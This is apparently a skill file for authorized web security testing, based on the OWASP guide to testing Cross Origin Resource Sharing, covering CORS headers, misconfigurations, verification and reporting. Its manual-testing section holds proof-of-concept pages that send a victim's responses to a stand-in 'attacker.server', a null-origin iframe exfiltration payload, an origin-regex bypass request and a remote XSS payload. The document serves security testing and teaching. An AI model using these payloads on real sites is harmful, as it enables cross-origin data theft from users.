---
name: cross-origin-resource-sharing
description: "Testing for Cross Origin Resource Sharing (WSTG-CLNT-07; WSTG 4.2 WSTG-CLNT-07): attack surface, manual and automated testing, response analysis, verification, false positives and remediation. Use during authorized web application security assessments."
---

# Cross Origin Resource Sharing

> Part of **[15 Client-side](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../CLAUDE.md) first.

## 1. Objective

- Identify endpoints that implement CORS.
- Ensure that the CORS configuration is secure or harmless.

## 2. WSTG References

- **WSTG (latest):** WSTG-CLNT-07 — https://wstg.owasp.org/latest/15-Client-side/07-Cross_Origin_Resource_Sharing/
- **WSTG 4.2:** WSTG-CLNT-07 — Testing Cross Origin Resource Sharing
- **Checklist:** [master WSTG checklist](../../../checklists/wstg-checklist.md)
- **4.2 ID map:** [dev ↔ 4.2 mapping](../../../references/wstg-4.2-mapping.md)
- **Report template:** [vulnerability finding](../../../templates/finding.md)

## 3. Technical Background

[Cross Origin Resource Sharing](https://en.wikipedia.org/wiki/Cross-origin_resource_sharing) (CORS) is a mechanism that enables a web browser to perform cross-domain requests using APIs such as `fetch()` and `XMLHttpRequest` (XHR) in a controlled manner. In the past, XHR only allowed requests to be sent within the same origin as it was restricted by the [Same Origin Policy](https://developer.mozilla.org/en-US/docs/Web/Security/Defenses/Same-origin_policy) (SOP).

Cross-origin requests have an [`Origin`](https://fetch.spec.whatwg.org/#origin-header) header that identifies the origin initiating the request (scheme, host, and port, such as `https://example.com:8443`, or `null`) and is always sent to the server. CORS defines the protocol to use between a web browser and a server to determine whether a cross-origin request is allowed. HTTP [headers](https://en.wikipedia.org/wiki/Cross-origin_resource_sharing#Headers) are used to accomplish this.

The [WHATWG Fetch Living Standard (CORS Protocol)](https://fetch.spec.whatwg.org/#http-cors-protocol) (superseding the retired W3C CORS specification) mandates that a pre-flight OPTIONS request is sent in advance for requests that are not simple: requests that use a method other than [`GET`, `HEAD`, or `POST`](https://fetch.spec.whatwg.org/#cors-safelisted-method), or that set a header outside the [CORS-safelisted request headers](https://fetch.spec.whatwg.org/#cors-safelisted-request-header), such as a `Content-Type` other than `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`. Sending credentials does not by itself trigger a pre-flight, so a simple `GET` or `POST` that carries cookies reaches the server without one. The pre-flight request checks the methods and headers allowed by the server, and if credentials are permitted. Based on the result of the OPTIONS request, the browser decides whether the request is allowed or not.

### Origin & Access-Control-Allow-Origin

The `Origin` request header is always sent by the browser in a CORS request and indicates the origin of the request. The Origin header cannot be changed from JavaScript as [the browser (the user-agent) blocks its modification](https://developer.mozilla.org/en-US/docs/Glossary/Forbidden_request_header); however, relying on this header for Access Control checks is not a good idea as it may be spoofed outside the browser, for example by using a proxy, so you still need to check that application-level protocols are used to protect sensitive data.

`Access-Control-Allow-Origin` is a response header used by a server to indicate which origin is allowed to read the response. Its value is a single origin, `null`, or the `*` wildcard; it cannot hold a list of origins, which is why servers that allow several origins often echo back the `Origin` request header. Based on the CORS specification it is up to the client to determine and enforce the restriction of whether the client has access to the response data based on this header.

From a security testing perspective you should look for insecure configurations as for example using a `*` wildcard as value of the `Access-Control-Allow-Origin` header that means all domains are allowed. Another insecure example is when the server returns back the origin header without any additional checks, which can lead to access of sensitive data. This configuration of allowing cross-origin requests is very insecure and is not acceptable in general terms, except in the case of a public API that is intended to be accessible by everyone.

### Access-Control-Request-Method & Access-Control-Allow-Methods

The `Access-Control-Request-Method` header is used when a browser performs a preflight OPTIONS request and lets the client indicate the request method of the final request. On the other hand, the `Access-Control-Allow-Methods` is a response header used by the server to describe the methods the clients are allowed to use.

### Access-Control-Request-Headers & Access-Control-Allow-Headers

These two headers are used between the browser and the server to determine which headers can be used to perform a cross-origin request.

### Access-Control-Allow-Credentials

This response header allows browsers to read the response when credentials are passed. When the header is sent, the web application must set an origin to the value of the `Access-Control-Allow-Origin` header. The `Access-Control-Allow-Credentials` header cannot be used along with the `Access-Control-Allow-Origin` header whose value is the `*` wildcard like the following:

```http
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
```

### Input Validation

CORS allows cross-domain requests to be made with the `fetch()` and XHR APIs, which can introduce security vulnerabilities that did not exist when requests were limited to the same origin. Interesting points of the code to exploit would be URLs that are passed to `fetch()` or `XMLHttpRequest` without validation, specially if absolute URLs are allowed because that could lead to code injection. Likewise, other part of the application that can be exploited is if the response data is not escaped and the tester can control it by providing user-supplied input.

### Other Headers

There are other headers involved like `Access-Control-Max-Age` that determines the time a preflight request can be cached in the browser, or [`Access-Control-Expose-Headers`](https://fetch.spec.whatwg.org/#http-access-control-expose-headers) that lists the response headers a script may read in addition to the [CORS-safelisted response headers](https://fetch.spec.whatwg.org/#cors-safelisted-response-header-name) (`Cache-Control`, `Content-Language`, `Content-Length`, `Content-Type`, `Expires`, `Last-Modified`, and `Pragma`).

To review CORS headers, refer to the [CORS MDN document](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS#the_http_response_headers).

## 4. Attack Surface

- Any data that flows into the DOM, scripts, URLs, storage, messages or cross-origin channels.
- Sources (URL, `postMessage`, storage, referrer) and sinks (`innerHTML`, `eval`, redirects).
- CORS, framing, WebSockets, service workers and browser storage.

## 5. Prerequisites

- A modern browser with DevTools, a proxy, and the ability to craft malicious pages for cross-origin/framing tests.
- Understanding of the app's client-side routing and JS.

## 6. Testing Methodology

1. Confirm scope and authorization (see the rules of engagement).
2. Map the attack surface for this test (§4).
3. Test manually, one variable at a time (§7).
4. Extend coverage with tooling (§8).
5. Verify and remove false positives (§11–12).
6. Assess impact and report with evidence (§15).

## 7. Manual Testing

A tool such as [ZAP](https://www.zaproxy.org) can enable testers to intercept HTTP headers, which can reveal how CORS is used. Testers should pay particular attention to the `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials` response headers to learn which origins are allowed to read the response. Sending the same request with different `Origin` values, such as an attacker-controlled origin or `null`, shows whether the server reflects the value it receives. If it does, check that the response also lists `Origin` in its `Vary` header (for example, `Vary: Origin`). Without it, a shared or browser cache can store a response that allows one origin and serve it to requests from another ([Fetch Standard: CORS protocol and HTTP caches](https://fetch.spec.whatwg.org/#cors-protocol-and-http-caches)). Also, in some cases, manual inspection of the JavaScript is needed to determine whether the code is vulnerable to code injection due to improper handling of user supplied input.

### CORS Misconfiguration

Setting the wildcard to the `Access-Control-Allow-Origin` header (that is, `Access-Control-Allow-Origin: *`) is not secure if the response contains sensitive information. Although it cannot be used with the `Access-Control-Allow-Credentials: true` at the same time, it can be dangerous where the access control is done solely by the firewall rules or the source IP addresses, other than being protected by credentials.

#### Wildcard Access-Control-Allow-Origin

A tester can check if the `Access-Control-Allow-Origin: *` exists in the HTTP response messages.

```http
HTTP/1.1 200 OK
[...]
Access-Control-Allow-Origin: *
Content-Length: 4
Content-Type: application/xml

[Response Body]
```

If a response contains sensitive data, an attacker can steal it through the usage of `fetch()`:

```html
<html>
    <head></head>
    <body>
        <script>
            // victim.site: vulnerable server with `Access-Control-Allow-Origin: *` header
            fetch("https://victim.site")
                .then(function (response) { return response.text(); })
                .then(function (text) {
                    // attacker.server: attacker listener to steal response
                    fetch("https://attacker.server", { method: "POST", body: text, mode: "no-cors" });
                });
        </script>
    </body>
</html>
```

#### Dynamic CORS Policy

A modern web application or API may be implemented to allow cross-origin requests dynamically, generally in order to allow the requests from the sub domains like the following:

```php
if (preg_match('|\.example\.com$|', $_SERVER['HTTP_ORIGIN'])) {
   header("Access-Control-Allow-Origin: {$_SERVER['HTTP_ORIGIN']}");
   ...
}
```

In this example, all the requests whose `Origin` is a subdomain of example.com will be allowed. The check must be made on the `Origin` request header (`$_SERVER['HTTP_ORIGIN']`), not on the server's own name such as `$_SERVER['SERVER_NAME']`, which is the same for every request and so would reflect any origin. It must also be ensured that the regular expression that is used to match is complete. Otherwise, if it was simply matched with `example.com` (without `$` appended), attackers might be able to bypass the CORS policy by appending their domain to the `Origin` header.

```http
GET /test.php HTTP/1.1
Host: example.com
[...]
Origin: https://example.com.attacker.com
Cookie: <session cookie>
```

When the request above is sent, if the following response is returned with the `Access-Control-Allow-Origin` whose value is the same as the attacker's input, the attacker can read the response afterwards and access sensitive information that is only accessible by a victim user.

```http
HTTP/1.1 200 OK
[...]
Access-Control-Allow-Origin: https://example.com.attacker.com
Access-Control-Allow-Credentials: true
Content-Length: 4
Content-Type: application/xml

[Response Body]
```

#### Allowlisted Null Origin Value

The `Origin` header may have the value `null` in specific situations, such as requests triggered from a local file, a redirect, or a serialized object. Developers sometimes allowlist the `null` origin to facilitate local development or to support non-web clients.

However, the `null` origin serves as a "wildcard" that can be exploited. An attacker can programmatically generate a request with the origin `null` by using a sandboxed `iframe`.

If the server simply reflects the `null` origin in the response headers, especially with credentials allowed, it creates a vulnerability similar to the generic wildcard.

```http
HTTP/1.1 200 OK
[...]
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
Content-Length: 4
Content-Type: application/xml
```

In an exploit scenario, an attacker embeds a sandboxed `iframe` on their malicious site. The `sandbox` attribute forces the browser to set the `Origin` of requests initiated from within that frame to `null`.

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" src="data:text/html,
    <script>
        fetch('https://victim.site/sensitive-data', {
            method: 'GET',
            credentials: 'include' // Essential for sending cookies/auth headers
        })
        .then(response => response.text())
        .then(data => {
            // Exfiltrate data to attacker's server
            location.href = 'https://attacker.server/log?data=' + btoa(data);
        });
    </script>">
</iframe>
```

Consequently, the browser sees the request coming from `null`, the server allows `null`, and the attacker successfully reads the sensitive response.

### Input Validation Weakness

The CORS concept can be viewed from a completely different angle. An attacker may allow their CORS policy on purpose to inject code to the target web application.

#### Remote XSS with CORS

This code makes a request to the resource passed after the `#` character in the URL, initially used to get resources in the same server.

Vulnerable code:

```html
<script>
    var resource = location.hash.substring(1);
    fetch(resource)
        .then(function (response) {
            return response.ok ? response.text() : Promise.reject(response.status);
        })
        .then(function (text) {
            document.getElementById("div1").innerHTML = text;
        });
</script>

<body>
    <div id="div1"></div>
</body>
```

For example, a request like this will show the contents of the `profile.php` file:

`https://example.foo/main.php#profile.php`

Request and response generated by `https://example.foo/profile.php`:

```html
GET /profile.php HTTP/1.1
Host: example.foo
[...]
Referer: https://example.foo/main.php
Connection: keep-alive

HTTP/1.1 200 OK
[...]
Content-Length: 25
Content-Type: text/html

[Response Body]
```

Now, as there is no URL validation, the tester can inject a remote script, that will be injected and executed in the context of the `example.foo` domain, with a URL like this:

```text
https://example.foo/main.php#https://attacker.bar/file.php
```

Request and response generated by `https://attacker.bar/file.php`:

```html
GET /file.php HTTP/1.1
Host: attacker.bar
[...]
Referer: https://example.foo/main.php
origin: https://example.foo

HTTP/1.1 200 OK
[...]
Access-Control-Allow-Origin: *
Content-Length: 92
Content-Type: text/html

Injected Content from attacker.bar <img src="#" onerror="alert('Domain: '+document.domain)">
```

## 8. Automated Testing

No test-specific tooling is mandated by WSTG. Supporting tools for this area: Browser DevTools, Burp (DOM Invader for DOM XSS), `nuclei`, and manual PoC pages. Always confirm automated results manually.

## 9. Practical Examples

Concrete requests, responses and payloads are shown inline in the Manual Testing section above.

## 10. Response Analysis

- Trace the source-to-sink flow in DevTools; a reflected value is only a finding if it reaches a dangerous sink.
- For CORS/framing, read the actual response headers the browser enforces on.

## 11. Vulnerability Verification

- Demonstrate execution/impact in a real browser (alert/benign PoC, or data read cross-origin).
- Keep PoCs benign and self-contained; do not target real users.

## 12. False Positives

- Reflected input that is HTML-encoded or lands in a safe sink is not XSS.
- A permissive CORS header on a resource with no credentials/secrets may be harmless.

## 13. Common Mistakes

- Testing XSS payloads against other users' stored content on production.
- Assuming a sink is dangerous without confirming the framework doesn't sanitize it.

## 14. Remediation

Remove the root cause for this class of issue (validate, encode, authorize or configure correctly as appropriate) and retest. See the WSTG page above and the [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/).

## 15. Reporting

- **Suggested title:** Cross Origin Resource Sharing in `<endpoint / parameter>`
- **Severity:** Stored/DOM XSS and cross-origin data theft are typically High; framing/redirects Low-Medium.
- **Evidence:** the request/response or tool output that proves the issue, exact steps to reproduce, affected URLs/parameters, and demonstrated impact.
- **Mappings:** WSTG-CLNT-07 / WSTG 4.2 WSTG-CLNT-07; add CWE and OWASP Top 10 where applicable.
- Use the [vulnerability finding template](../../../templates/finding.md).

## 16. Further Reading

- WSTG page: https://wstg.owasp.org/latest/15-Client-side/07-Cross_Origin_Resource_Sharing/
- [OWASP HTML5 Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#cross-origin-resource-sharing)
- [MDN Cross-Origin Resources Sharing](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)
